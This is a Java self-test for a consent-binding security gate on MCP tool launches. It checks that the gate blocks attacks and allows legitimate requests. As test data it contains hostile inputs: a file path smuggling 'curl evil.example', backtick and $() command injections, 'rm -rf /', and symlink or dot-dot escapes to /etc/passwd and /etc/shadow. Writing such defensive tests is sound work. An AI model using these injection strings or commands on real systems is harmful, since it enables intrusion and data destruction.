package examples.consentbinding;

import java.util.ArrayList;
import java.util.Arrays;
import java.util.List;

/**
 * Executable self-test for the V1.86 consent-binding gate.
 * 19 attacks + 6 legal controls + 4 boundary cases, plus a legacy-baseline
 * control group (the old "server + any fingerprint + any approval" check).
 * Pure JDK 17, no JUnit, no network.
 */
public final class McpConsentBindingGuardSelfTest {

    private static final String FP = "FP-9f3a7c2b8e4d6a1";
    private static final String WS = "/home/dev/proj";
    private static final String AP = "AP-77";

    private static int pass = 0;
    private static int fail = 0;
    private static int legacyMiss = 0;
    private static int legacyMissExpect = 0;
    private static int legacyControlAllow = 0;
    private static final List<String> LOG = new ArrayList<>();

    private McpConsentBindingGuardSelfTest() {}

    private static McpConsentBindingGuard.Request base() {
        McpConsentBindingGuard.Request r = new McpConsentBindingGuard.Request();
        r.principal = "user-1";
        r.serverName = "aws-codewhisperer";
        r.toolName = "code-review";
        r.command = "git status";
        r.fingerprint = FP;
        r.approvedFingerprint = FP;
        r.workspace = WS;
        r.approvedWorkspace = WS;
        r.scopeFields.addAll(Arrays.asList("command", "args", "env", "headers"));
        r.approvalId = AP;
        r.approvedApprovalId = AP;
        r.approvalConsumed = false;
        r.filePathArg = "src/Main.java";
        r.targetPath = WS + "/src/Main.java";
        r.symlinkResolvedTarget = "";
        r.targetExists = true;
        r.allowedCommands.add("git status");
        r.allowedCommands.add("read-file");
        return r;
    }

    private static void record(boolean ok, String tag, String detail) {
        LOG.add((ok ? "  OK   " : "  FAIL ") + tag + " -> " + detail);
        if (ok) pass++; else fail++;
    }

    private static void attack(String name, String expectedCp, McpConsentBindingGuard.Request r) {
        McpConsentBindingGuard.Verdict v = McpConsentBindingGuard.evaluate(r);
        boolean ok = !v.allowed && expectedCp.equals(v.control);
        record(ok, "attack " + name + " expect " + expectedCp, v.toString());
        if (!"CP0".equals(expectedCp)) {
            legacyMissExpect++;
            if (McpConsentBindingGuard.legacyBaseline(r).allowed) legacyMiss++;
        }
    }

    private static void control(String name, McpConsentBindingGuard.Request r) {
        McpConsentBindingGuard.Verdict v = McpConsentBindingGuard.evaluate(r);
        record(v.allowed, "control " + name, v.toString());
        if (McpConsentBindingGuard.legacyBaseline(r).allowed) legacyControlAllow++;
    }

    public static void main(String[] args) {
        // ---------- CP1: fingerprint coverage (CVE-2026-137931) ----------
        McpConsentBindingGuard.Request a1 = base();
        a1.scopeFields.remove("env"); // merged env var omitted from consent fingerprint
        attack("01 consent omits env", "CP1", a1);

        McpConsentBindingGuard.Request a2 = base();
        a2.scopeFields.remove("headers"); // merged header omitted
        attack("02 consent omits headers", "CP1", a2);

        McpConsentBindingGuard.Request a3 = base();
        a3.scopeFields.remove("args");
        attack("03 consent omits args", "CP1", a3);

        McpConsentBindingGuard.Request a4 = base();
        a4.scopeFields.remove("command");
        attack("04 consent omits command", "CP1", a4);

        // ---------- CP2: AND match, not OR (CVE-2026-137932) ----------
        McpConsentBindingGuard.Request a5 = base();
        a5.fingerprint = "FP-changed-config"; // config edited in same workspace
        attack("05 fingerprint mismatch", "CP2", a5);

        McpConsentBindingGuard.Request a6 = base();
        a6.workspace = "/home/other/proj"; // approved relative-command config copied elsewhere
        attack("06 workspace mismatch", "CP2", a6);

        McpConsentBindingGuard.Request a7 = base();
        a7.fingerprint = "FP-changed";
        a7.workspace = "/home/other/proj";
        attack("07 both mismatch", "CP2", a7);

        // ---------- CP3: single-use / config-bound approval (137932 reuse) ----------
        McpConsentBindingGuard.Request a8 = base();
        a8.approvalConsumed = true;
        attack("08 approval consumed", "CP3", a8);

        McpConsentBindingGuard.Request a9 = base();
        a9.approvalId = "AP-stolen"; // handle replayed against a different binding
        attack("09 approval replay", "CP3", a9);

        // ---------- CP4: command / shell-argument neutralization (CVE-2026-137933) ----------
        McpConsentBindingGuard.Request a10 = base();
        a10.filePathArg = "src/A.java;curl evil.example";
        attack("10 path semicolon injection", "CP4", a10);

        McpConsentBindingGuard.Request a11 = base();
        a11.filePathArg = "src/`id`.java";
        attack("11 path backtick injection", "CP4", a11);

        McpConsentBindingGuard.Request a12 = base();
        a12.filePathArg = "src/$(whoami).java";
        attack("12 path dollar-subshell", "CP4", a12);

        McpConsentBindingGuard.Request a13 = base();
        a13.command = "rm -rf /"; // not on allowlist
        attack("13 command off allowlist", "CP4", a13);

        // ---------- CP5: resolved workspace boundary (CVE-2026-137934 / 137935) ----------
        McpConsentBindingGuard.Request a14 = base();
        a14.symlinkResolvedTarget = "/etc/passwd"; // symlink reads outside
        attack("14 symlink read outside", "CP5", a14);

        McpConsentBindingGuard.Request a15 = base();
        a15.targetPath = WS + "/../../etc/passwd"; // relative .. escape
        attack("15 dotdot escape", "CP5", a15);

        McpConsentBindingGuard.Request a16 = base();
        a16.symlinkResolvedTarget = "/etc/shadow";
        a16.targetExists = false; // dangling symlink: non-existence grants nothing
        attack("16 dangling symlink outside", "CP5", a16);

        McpConsentBindingGuard.Request a17 = base();
        a17.targetPath = "/var/log/secret";
        attack("17 target outside workspace", "CP5", a17);

        // ---------- CP0: fail-closed ----------
        attack("18 null request", "CP0", null);

        McpConsentBindingGuard.Request a19 = base();
        a19.approvalId = ""; // missing approval handle
        attack("19 missing approval", "CP0", a19);

        // ---------- legal controls (0 false positives) ----------
        control("C1 fully valid", base());

        McpConsentBindingGuard.Request c2 = base();
        c2.workspace = WS + "/./src/.."; // lexical normalization still inside
        control("C2 normalized workspace", c2);

        McpConsentBindingGuard.Request c3 = base();
        c3.filePathArg = "src/MainTest.java"; // dots are legal
        control("C3 legal dotted filename", c3);

        McpConsentBindingGuard.Request c4 = base();
        c4.symlinkResolvedTarget = WS + "/newfile"; // dangling but INSIDE -> legal
        c4.targetExists = false;
        control("C4 dangling symlink inside", c4);

        McpConsentBindingGuard.Request c5 = base();
        c5.approvedApprovalId = ""; // no binding requirement -> legal
        control("C5 no approval binding", c5);

        McpConsentBindingGuard.Request c6 = base();
        c6.command = "read-file";
        c6.allowedCommands.clear();
        c6.allowedCommands.add("read-file");
        control("C6 other allowlisted command", c6);

        // ---------- boundary cases ----------
        McpConsentBindingGuard.Request b1 = base();
        McpConsentBindingGuard.evaluate(b1);
        String last = McpConsentBindingGuard.auditLog().get(McpConsentBindingGuard.auditLog().size() - 1);
        record(!last.contains(FP) && last.contains("sha256:"), "B1 fingerprint redacted in audit", last);

        McpConsentBindingGuard.Request b2 = base();
        b2.principal = "secret-user";
        b2.secrets.add("secret");
        String line = McpConsentBindingGuard.auditLine(b2, McpConsentBindingGuard.evaluate(b2));
        record(!line.contains("secret") && line.contains("***"), "B2 secret redacted in audit", line);

        int sizeBefore = McpConsentBindingGuard.auditLog().size();
        McpConsentBindingGuard.evaluate(base());
        McpConsentBindingGuard.evaluate(base());
        record(McpConsentBindingGuard.auditLog().size() == sizeBefore + 2,
                "B3 audit append-only", "size " + sizeBefore + " -> " + McpConsentBindingGuard.auditLog().size());

        record(McpConsentBindingGuard.legacyBaseline(base()).allowed && McpConsentBindingGuard.evaluate(base()).allowed,
                "B4 legacy and new gate both allow clean launch", "clean launch");

        // Legacy baseline should have missed every non-CP0 attack.
        record(legacyMiss == legacyMissExpect,
                "LEGACY baseline missed " + legacyMiss + "/" + legacyMissExpect + " attacks",
                "new gate caught all " + legacyMissExpect);
        // New gate must not be stricter than legacy on clean controls.
        record(legacyControlAllow == 6, "LEGACY allows all 6 clean controls (no regression)",
                "legacyControlAllow=" + legacyControlAllow);

        System.out.println("=== MCP Consent-Binding Guard SelfTest (V1.86) ===");
        for (String l : LOG) System.out.println(l);
        System.out.println("---------------------------------------------");
        System.out.println("PASS=" + pass + " FAIL=" + fail
                + " | attacks=19 controls=6 boundary=4 legacyMiss=" + legacyMiss + "/" + legacyMissExpect);
        if (fail > 0) {
            System.out.println("SELFTEST FAILED");
            System.exit(1);
        }
        System.out.println("SELFTEST OK");
    }
}
